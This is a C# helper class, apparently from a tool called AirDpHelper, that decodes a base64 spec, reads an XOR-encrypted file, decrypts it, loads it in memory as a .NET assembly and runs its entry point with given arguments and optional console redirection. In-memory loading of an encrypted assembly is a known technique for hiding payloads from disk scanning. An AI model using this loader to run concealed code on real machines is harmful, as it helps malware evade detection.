using System;
using System.IO;
using System.Reflection;
using System.Text;

namespace AirDpHelper
{
    public class Helper
    {
        public static int Run(string spec)
        {
            StreamWriter sw = null;
            try
            {
                try { File.WriteAllText(Path.Combine(Path.GetTempPath(), "airdp_helper_dbg.txt"), "spec=" + (spec ?? "<null>")); } catch { }
                string text = Encoding.UTF8.GetString(Convert.FromBase64String(spec));
                string[] parts = text.Split('\n');
                string payload = parts.Length > 0 ? parts[0] : "";
                string key = parts.Length > 1 ? parts[1] : "";
                string log = parts.Length > 2 ? parts[2] : "";
                string argText = parts.Length > 3 ? parts[3] : "";
                string[] pargs = argText.Length > 0 ? argText.Split('\u001f') : new string[0];
                try { File.AppendAllText(Path.Combine(Path.GetTempPath(), "airdp_helper_dbg.txt"), "\nreading=" + payload); } catch { }
                byte[] enc = File.ReadAllBytes(payload);
                if (key == null || key.Length == 0) throw new InvalidOperationException("empty key; spec parts=" + parts.Length);
                byte[] kb = Encoding.UTF8.GetBytes(key);
                try { File.AppendAllText(Path.Combine(Path.GetTempPath(), "airdp_helper_dbg.txt"), "\nenc=" + enc.Length + " kb=" + kb.Length + " log=" + log + " args=" + argText); } catch { }
                byte[] data = new byte[enc.Length];
                for (int i = 0; i < enc.Length; i++) data[i] = (byte)(enc[i] ^ kb[i % kb.Length]);
                Assembly asm = Assembly.Load(data);
                if (log != "") sw = new StreamWriter(log, false, new UTF8Encoding(false)) { AutoFlush = true };
                if (sw != null) { Console.SetOut(sw); Console.SetError(sw); }
                if (asm.EntryPoint != null)
                {
                    object[] invokeArgs = pargs.Length > 0 ? new object[] { pargs } : null;
                    asm.EntryPoint.Invoke(null, invokeArgs);
                    int holdMs = 0;
                    try { holdMs = int.Parse(Environment.GetEnvironmentVariable("AIRDP_HOLD_MS") ?? "0"); } catch { }
                    if (holdMs > 0) System.Threading.Thread.Sleep(holdMs);
                }
                return 0;
            }
            catch (Exception ex)
            {
                try { if (sw != null) sw.WriteLine("ERROR: " + ex); } catch { }
                try { File.WriteAllText(Path.Combine(Path.GetTempPath(), "airdp_helper_err.txt"), ex.ToString()); } catch { }
                return 1;
            }
            finally
            {
                try { if (sw != null) { sw.Flush(); sw.Dispose(); } } catch { }
            }
        }
    }
}
